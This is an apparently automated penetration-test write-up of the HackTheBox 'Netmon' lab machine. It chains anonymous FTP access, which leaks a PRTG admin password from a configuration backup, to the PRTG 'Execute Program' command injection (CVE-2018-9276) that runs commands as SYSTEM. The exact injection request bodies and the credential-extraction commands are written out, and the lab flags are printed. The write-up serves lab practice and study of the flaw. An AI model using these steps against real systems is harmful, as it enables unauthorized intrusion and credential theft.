# Netmon (HTB machine 177)

- **Difficulty** 29 (Easy), Windows
- **Started** 2026-11-26T07:04:09Z, IP `10.129.230.176`
- **ArTeX task** 10
- **User flag** `4c8ae28f45934551c67a0516528c4be2` — accepted
- **Root flag** `06290f4dc9c5c128d55e66a2fc618341` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 168 blobs referencing `10.129.230.176`.
- ArTeX task `10`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Authenticated PRTG Network Monitor 18.1.37 'Execute Program' notification parameter injection (CVE-2018-9276) executes arbitrary OS commands as NT AUTHORITY\\SYSTEM (finding #18, `command_injection`)
  - **high** — Anonymous FTP on Netmon exposes the Windows C: drive, including the user flag and the PRTG configuration backup containing the prtgadmin DB password (finding #19, `information_disclosure`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.230.176, HTTP port 80, Server: PRTG/18.1.37.13946, page title "PRTG Network Monitor (NETMON)". (finding #18)
- Endpoints: POST /public/checklogin.htm (auth), POST /editsettings (objecttype=notification), POST /api/notificationtest.htm (trigger). (finding #18)
- Parameters: address_10 (program), message_10 (parameters), timeout_10. (finding #18)
- Affected identity: any PRTG user with permission to edit notifications (here prtgadmin); result runs as NT AUTHORITY\SYSTEM. (finding #18)
- Credential path: prtgadmin password recovered from the FTP-exposed PRTG Configuration.old.bak; the file's value <password omitted> was stale and <password omitted> authenticated. (finding #18)
- Asset: 10.129.230.176 (HTB "Netmon"), Windows Server 2016 Standard (10.0 Build 14393). (finding #19)
- Interface: TCP/21, Microsoft FTP Service, anonymous authentication enabled, virtual/physical root at C:\. (finding #19)
- Readable paths confirmed: /, /Users, /Users/Public, /Users/Public/Desktop, /ProgramData, /ProgramData/Paessler, /ProgramData/Paessler/PRTG Network Monitor (+ Logs (System), Logs (Web Server)), /ProgramData/Paessler/PRTG Network Monitor/PRTG Configuration.old.bak, .old. (finding #19)
- Related application: PRTG Network Monitor 18.1.37.13946 on TCP/80 (credential from this finding used in finding #18). (finding #19)
- Note: ProgramData is a hidden/system directory — not returned by LIST /, but fully accessible when addressed by path. (finding #19)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #18 (critical, `command_injection`) — Authenticated PRTG Network Monitor 18.1.37 'Execute Program' notification parameter injection (CVE-2018-9276) executes arbitrary OS commands as NT AUTHORITY\\SYSTEM**
- **Enumeration / affected scope:** (1) Asset: 10.129.230.176, HTTP port 80, Server: PRTG/18.1.37.13946, page title "PRTG Network Monitor (NETMON)". (2) Endpoints: POST /public/checklogin.htm (auth), POST /editsettings (objecttype=notification), POST /api/notificationtest.htm (trigger). (3) Parameters: address_10 (program), message_10 (parameters), timeout_10. (4) Affected identity: any PRTG user with permission to edit notifications (here prtgadmin); result runs as NT AUTHORITY\SYSTEM. (5) Credential path: prtgadmin password recovered from the FTP-exposed PRTG Configuration.old.bak; the file's value <password omitted> was stale and <password omitted> authenticated.
- **Attack path:** PRTG Network Monitor 18.1.37.13946 on 10.129.230.176 (host "NETMON") passes the "Execute Program" notification's *Program File* and *Parameters* fields into a shell command line without quoting or sanitization. An authenticated user (the leaked prtgadmin account was enough) can therefore break out of the intended program.exe <parameters> invocation with ; and execute arbitrary OS commands in the PRTG core-service context — NT AUTHORITY\SYSTEM (CVE-2018-9276).
- **Key reproduction steps:** (1) Authenticate: POST http://10.129.230.176/public/checklogin.htm with username=prtgadmin&password=<redacted> → 302 Location: /home (worker step 6154/6155: "LOGGED", /home 302). (2) Create/overwrite notification id 2018: POST http://10.129.230.176/editsettings with body objecttype=notification&id=2018&active_10=10&address_10=Demo EXE Notification - OutFile.ps1&message_10="C:\Users\Public\Desktop\poc1.txt;copy C:\Users\Administrator\Desktop\root.txt C:\Users\Public\Desktop\root.txt"&timeout_10=60 → 200 {"objid": "2018"}. (3) Trigger: POST http://10.129.230.176/api/notificationtest.htm with id=2018 → 200 ... EXE notification is queued up. (4) Wait ~8 s, then read the result over FTP: RETR /Users/Public/Desktop/root.txt → <hex omitted> (worker steps 6297/6298). (5) Privilege confirmation: repeat steps 2–3 with message_10="C:\Users\Public\Desktop\poc2.txt;whoami > C:\Users\Public\Desktop\whoami.txt", then RETR /Users/Public/Desktop/whoami.txt → UTF-16LE nt authority\system (worker step 6311/6312).
- **Outcome / measured impact:** 2 of 2 PowerShell (.ps1) payload variants executed: (a) copy C:\Users\Administrator\Desktop\root.txt C:\Users\Public\Desktop\root.txt → file appeared with <hex omitted>; (b) whoami > C:\Users\Public\Desktop\whoami.txt → file contained nt authority\system. 2 of 2 batch (.bat) &-style payloads executed only the head command (the redirect target out4.txt / a was created but the trailing copy / second token ran as a separate arg), showing the injection is reliable with ; + .ps1 and partially with &. Marker files out1.txt, out2.txt, out3.txt, out4.txt and poc1.txt were created on the target with successive timestamps (02:09–02:11), i.e. 5 of 5 triggered notifications spawned a process. Defense blocked nothing: no input validation, no allow-list, no privilege reduction. Proof basis: executed live against the target; output read back over anonymous FTP.

**Finding #19 (high, `information_disclosure`) — Anonymous FTP on Netmon exposes the Windows C: drive, including the user flag and the PRTG configuration backup containing the prtgadmin DB password**
- **Enumeration / affected scope:** (1) Asset: 10.129.230.176 (HTB "Netmon"), Windows Server 2016 Standard (10.0 Build 14393). (2) Interface: TCP/21, Microsoft FTP Service, anonymous authentication enabled, virtual/physical root at C:\. (3) Readable paths confirmed: /, /Users, /Users/Public, /Users/Public/Desktop, /ProgramData, /ProgramData/Paessler, /ProgramData/Paessler/PRTG Network Monitor (+ Logs (System), Logs (Web Server)), /ProgramData/Paessler/PRTG Network Monitor/PRTG Configuration.old.bak, .old. (4) Related application: PRTG Network Monitor 18.1.37.13946 on TCP/80 (credential from this finding used in finding #18). (5) Note: ProgramData is a hidden/system directory — not returned by LIST /, but fully accessible when addressed by path.
- **Attack path:** The FTP service on 10.129.230.176:21 (220 Microsoft FTP Service) accepts the anonymous:anonymous login and serves the entire C: volume as its root. An unauthenticated attacker can list C:\, read C:\Users\Public\Desktop\user.txt, and download PRTG Network Monitor configuration files — including PRTG Configuration.old.bak, which stores the PRTG system administrator database password in plaintext. That password disclosure is what enabled authenticated access to the PRTG console and, from there, SYSTEM-level RCE (CVE-2018-9276, finding #18).
- **Key reproduction steps:** (1) Confirm the port and service: nmap -p21 --script=banner 10.129.230.176 → 21/tcp open ftp, banner 220 Microsoft FTP Service. (2) Log in anonymously: ftp -p 10.129.230.176 → user anonymous, password anonymous → 230 User logged in, proceed. (3) List the volume root (LIST /) — the Windows system directories appear. (4) Read the user flag: RETR /Users/Public/Desktop/user.txt → <hex omitted>. (5) Download the configuration backup: RETR "/ProgramData/Paessler/PRTG Network Monitor/PRTG Configuration.old.bak" (1,153,755 bytes). (6) Extract the credential: tr -d '\r' < "PRTG Configuration.old.bak" | tr '>' '>\n' | grep -i -A3 dbpassword → <dbpassword> / <!-- User: prtgadmin --> / <password omitted> / </dbpassword>. (7) Use it against the PRTG console: POST http://10.129.230.176/public/checklogin.htm with username=prtgadmin&password=<redacted> → 302 Location: /home (the 2018 value returns 302 to the login page with errormsg=Your login has failed). (8) Confirm the boundary: LIST /Users/Administrator → 550 Access is denied.; STOR … → 550 Access is denied.
- **Outcome / measured impact:** 1 of 1 anonymous logins succeeded (230 User logged in); 6 entries under C:\ enumerated (.rnd, inetpub, PerfLogs, Program Files, Program Files (x86), Users, Windows). 1 of 1 user-flag reads succeeded unauthenticated: RETR /Users/Public/Desktop/user.txt → 34 bytes → <hex omitted>. 2 of 2 downloaded PRTG configuration files were readable: PRTG Configuration.old.bak (1,153,755 bytes) and PRTG Configuration.old (1,189,697 bytes); .dat (1,189,697 bytes) was listed and displayed the same ACL. 15 entries were listed in C:\ProgramData\Paessler\PRTG Network Monitor. 1 of 1 plaintext credential found: <dbpassword> <!-- User: prtgadmin --> <password omitted>. Credential reuse: 0 of 1 succeeded verbatim (2018 backup password → 302 .../public/login.htm?errormsg=Your login has failed), 1 of 1 succeeded with a year-incremented variant: prtgadmin:<redacted> → 302 Location: /home + OCTOPUS… session cookie. So the leaked value confirmed the username, password convention and year-rotation pattern; the live secret was the next year's value (unverified whether <password omitted> also appears in a later backup — only the 2018 backup was retrieved). Boundary of the anonymous account: 3 of 3 C:\Users\Administrator* paths denied (550 Access is denied); 1 of 1 write attempts denied (STOR … /rootcopy.bat → 550 Access is denied). Escape from the leak: after the credential-driven RCE, the same anonymous FTP channel read /Users/Public/Desktop/root.txt → <hex omitted>, confirming the leak fed a full SYSTEM compromise. Proof basis: executed live against the target (work#8, intent 158); no HTTP traffic was bound to this finding (bindings: [], evidence version 0), so evidence below is quoted from the recorded tool outputs.

### Privilege escalation

- **Finding #18 (critical) — Authenticated PRTG Network Monitor 18.1.37 'Execute Program' notification parameter injection (CVE-2018-9276) executes arbitrary OS commands as NT AUTHORITY\\SYSTEM:** PRTG Network Monitor 18.1.37.13946 on 10.129.230.176 (host "NETMON") passes the "Execute Program" notification's *Program File* and *Parameters* fields into a shell command line without quoting or sanitization. An authenticated user (the leaked prtgadmin account was enough) can therefore break out of the intended program.exe <parameters> invocation with ; and execute arbitrary OS commands in the PRTG core-service context — NT AUTHORITY\SYSTEM (CVE-2018-9276).
- **Finding #19 (high) — Anonymous FTP on Netmon exposes the Windows C: drive, including the user flag and the PRTG configuration backup containing the prtgadmin DB password:** The FTP service on 10.129.230.176:21 (220 Microsoft FTP Service) accepts the anonymous:anonymous login and serves the entire C: volume as its root. An unauthenticated attacker can list C:\, read C:\Users\Public\Desktop\user.txt, and download PRTG Network Monitor configuration files — including PRTG Configuration.old.bak, which stores the PRTG system administrator database password in plaintext. That password disclosure is what enabled authenticated access to the PRTG console and, from there, SYSTEM-level RCE (CVE-2018-9276, finding #18).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 177).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=10` has status `done`, completed `2026-11-26T07:13:30.966471+00:00`.
- Findings recorded for this task: 2 (finding IDs #18, #19).

### Source references

- Queue entry: `notes/queue.json` (id 177, slug `netmon-177`, state `solved`, retired `true`).
- Task record: `data/tasks/10/` (21 files; task name `HTB Netmon (10.129.230.176)`).
- Local ARTEX task DB findings: #18, #19.
- Captured transcripts: `data/transcripts/conv-19.jsonl`, `data/transcripts/conv-20.jsonl`, `data/transcripts/exp10-planner.jsonl`, `data/transcripts/exp10-worker-i158.jsonl`, `data/transcripts/exp10-worker-i164.jsonl`, `data/transcripts/exp10-worker-i166.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 168 blobs referencing `10.129.230.176`.
- Historical ARTEX run log: `.work/logs/box-177.log` (main checkout).
